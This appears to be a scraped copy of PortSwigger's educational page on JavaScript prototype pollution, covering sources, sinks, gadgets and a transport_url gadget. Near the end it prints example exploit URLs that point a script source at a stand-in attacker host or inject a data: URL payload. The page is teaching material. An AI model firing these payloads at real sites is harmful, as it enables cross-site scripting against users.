---
title: "What is prototype pollution? (Web Security Academy topic)"
author: PortSwigger
url: https://portswigger.net/web-security/prototype-pollution
date_published: n/a (living doc)
date_scraped: 2026-12-23
platform: portswigger
disclosed_report: none
bounty: not stated
vuln_class: prototype-pollution
---

<!-- Raw scraped text below. Public, non-paywalled content. Source material, never copied verbatim into skills. -->

# What is prototype pollution?

Prototype pollution = a JavaScript vulnerability that lets an attacker add arbitrary properties to
global object prototypes, which are then inherited by user-defined objects. Often unexploitable
standalone, but it lets an attacker control properties of objects that would otherwise be
inaccessible; if the app then handles an attacker-controlled property unsafely, it chains with other
bugs. Client-side -> commonly DOM XSS. Server-side -> can reach RCE.

## How it arises
Typically when a JS function recursively merges an object containing user-controllable properties into
an existing object without sanitizing keys. Attacker injects a key like `__proto__` with arbitrary
nested properties. Because `__proto__` has special meaning, the merge assigns the nested properties to
the object's PROTOTYPE instead of the object itself:
`targetObject.__proto__.evilProperty = 'payload';` -> JS treats `__proto__` as a getter for the
prototype, so `evilProperty` lands on `Object.prototype`. All objects then inherit it unless they have
their own matching property. Usually the built-in global `Object.prototype` is polluted.

Three key components for exploitation:
- **Source** - any input that lets you poison prototype objects with arbitrary properties.
- **Sink** - a JS function or DOM element that enables arbitrary code / command execution.
- **Gadget** - a property that is passed into a sink without filtering/sanitization AND is
  attacker-controllable via prototype pollution. A property CANNOT be a gadget if it's defined
  directly on the object (own property takes precedence). Robust sites may set prototype to `null`.

## Sources
- **The URL** via query string or fragment (hash). Example:
  `https://vulnerable-website.com/?__proto__[evilProperty]=payload`. A URL parser may interpret
  `__proto__` as an arbitrary string, but when merged into an object, the assignment hits the
  prototype.
- **JSON-based input**. `JSON.parse()` treats any key, including `__proto__`, as an arbitrary string:
  `JSON.parse('{"__proto__": {"evilProperty": "payload"}}')` produces an object that actually HAS an
  own property `__proto__` (unlike an object literal). If later merged without key sanitization ->
  pollution.
- **Web messages** (postMessage).

## Example gadget (transport_url)
Libraries read config options and fall back to defaults when a property is absent:
`let transport_url = config.transport_url || defaults.transport_url;`
If the lib then builds a script reference:
```
let script = document.createElement('script');
script.src = `${transport_url}/example.js`;
document.body.appendChild(script);
```
If developers never set `config.transport_url`, it's a gadget. Pollute `Object.prototype.transport_url`
and the config object inherits it as the script `src`:
`https://vulnerable-website.com/?__proto__[transport_url]=//evil-user.net`
Or embed XSS directly via a data: URL (trailing `//` comments out the hardcoded `/example.js`):
`https://vulnerable-website.com/?__proto__[transport_url]=data:,alert(1);//`

Next: client-side PP, server-side PP, preventing PP.
